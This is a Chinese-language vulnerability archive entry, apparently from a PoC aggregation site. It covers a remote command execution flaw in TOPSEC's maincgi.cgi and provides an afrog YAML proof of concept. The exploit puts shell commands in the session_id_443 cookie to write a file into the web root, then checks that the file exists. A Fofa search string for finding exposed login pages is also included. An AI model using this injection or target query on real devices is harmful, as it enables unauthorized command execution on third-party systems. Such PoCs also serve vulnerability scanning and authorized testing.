---
title: 'topsec-maincgi-rce: 天融信TOPSEC_maincgi.cgi远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: 天融信
product: topsec maincgi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-maincgi-rce.yaml
biupoc_url: https://poc.biu.life/ti/k03U1M3IpOZlKk1_PVxq4zzGwslSREnhR_9pL4DdBjJeExc72BytnYf7cgYlJKPejXOCZ16U0ADdgepeLb1D6-pSdjjZKScw6h-aq17cUR2mHgNFTA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_maincgi.cgi%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://stack.chaitin.com/techblog/detail/289
- https://blog.csdn.net/wintercc1219/article/details/136028029
- https://blog.csdn.net/qq_36618918/article/details/135381211
- https://blog.csdn.net/jjjj1029056414/article/details/135375807
- https://blog.csdn.net/m0_61869253/article/details/137548690
- https://cn-sec.com/archives/2385201.html
- https://cn-sec.com/archives/2358393.html
- https://github.com/AboSteam/POPC/blob/main/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_maincgi.cgi%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/2355927.html
---

# topsec-maincgi-rce: 天融信TOPSEC_maincgi.cgi远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k03U1M3IpOZlKk1_PVxq4zzGwslSREnhR_9pL4DdBjJeExc72BytnYf7cgYlJKPejXOCZ16U0ADdgepeLb1D6-pSdjjZKScw6h-aq17cUR2mHgNFTA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：topsec maincgi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: title="Web User Login" && body="/cgi/maincgi.cgi?Url=VerifyCode"

## PoC

```yaml
id: topsec-maincgi-rce

info:
  name: 天融信TOPSEC_maincgi.cgi远程命令执行
  author: zan8in
  severity: critical
  verified: false
  description: |-
    Fofa: title="Web User Login" && body="/cgi/maincgi.cgi?Url=VerifyCode"
  reference:
    - https://mp.weixin.qq.com/s/4lParHiO8AD6RgC0H-tP6g
  tags: topsec,rce
  created: 2024/02/29

set:
  randstr: randomLowercase(16)
  filename: randomLowercase(8)
rules:
  r0:
    request:
      method: GET
      path: /cgi/maincgi.cgi?Url=check
      headers:
        Cookie: session_id_443=1|echo '{{randstr}}' >> /www/htdocs/site/image/{{filename}}.txt;
    expression: response.status == 200 && response.body.bcontains(b'alert') && response.body.bcontains(b'window.opener')
  r1:
    request:
      method: GET
      path: /site/image/{{filename}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randstr))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_topsec-maincgi-rce-天融信topsec-maincgi-cgi远程命令执行.yaml`](../../pocs/2025/2025_topsec-maincgi-rce-天融信topsec-maincgi-cgi远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-maincgi-rce.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_maincgi.cgi%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://stack.chaitin.com/techblog/detail/289
- https://blog.csdn.net/wintercc1219/article/details/136028029
- https://blog.csdn.net/qq_36618918/article/details/135381211
- https://blog.csdn.net/jjjj1029056414/article/details/135375807
- https://blog.csdn.net/m0_61869253/article/details/137548690
- https://cn-sec.com/archives/2385201.html
- https://cn-sec.com/archives/2358393.html
- https://github.com/AboSteam/POPC/blob/main/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_maincgi.cgi%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/2355927.html
